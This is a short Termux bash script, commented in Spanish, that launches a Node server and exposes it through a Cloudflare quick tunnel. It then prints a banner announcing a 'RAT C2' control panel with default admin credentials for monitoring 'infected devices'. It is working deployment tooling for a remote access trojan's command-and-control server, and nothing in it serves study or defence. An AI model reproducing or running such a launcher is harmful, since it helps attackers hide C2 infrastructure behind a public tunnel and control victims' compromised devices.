#!/data/data/com.termux/files/usr/bin/bash
cd /data/data/com.termux/files/home/repositorio-web-hack
termux-wake-lock
pkill -f "node index" 2>/dev/null
pkill -f cloudflared 2>/dev/null
sleep 1
node index.js > /tmp/server.log 2>&1 &
echo "[1/3] Servidor iniciado"
sleep 3
cloudflared tunnel --url http://localhost:8000 > /tmp/tunnel.log 2>&1 &
echo "[2/3] Tunel iniciado, esperando URL..."
for i in $(seq 1 15); do
  url=$(grep -oP 'https://[a-z0-9-]+\.trycloudflare\.com' /tmp/tunnel.log 2>/dev/null | head -1)
  if [ -n "$url" ]; then
    echo ""
    echo "╔══════════════════════════════════════════╗"
    echo "║     PANEL DE CONTROL + RAT C2           ║"
    echo "╠══════════════════════════════════════════╣"
    echo "║  $url/dashboard  "
    echo "║                                          ║"
    echo "║  Usuario: admin                          ║"
    echo "║  Clave:   admin123                       ║"
    echo "║                                          ║"
    echo "║  Pestaña RAT en el panel para            ║"
    echo "║  monitorear dispositivos infectados      ║"
    echo "╚══════════════════════════════════════════╝"
    echo ""
    echo "Minimizá Termux y abrí esa URL en Chrome"
    echo ""
    echo "Para detener todo: pkill -f node && pkill -f cloudflared"
    exit 0
  fi
  sleep 1
done
echo "[3/3] Error: No se obtuvo URL del tunel"
echo "Revisá: cat /tmp/tunnel.log"
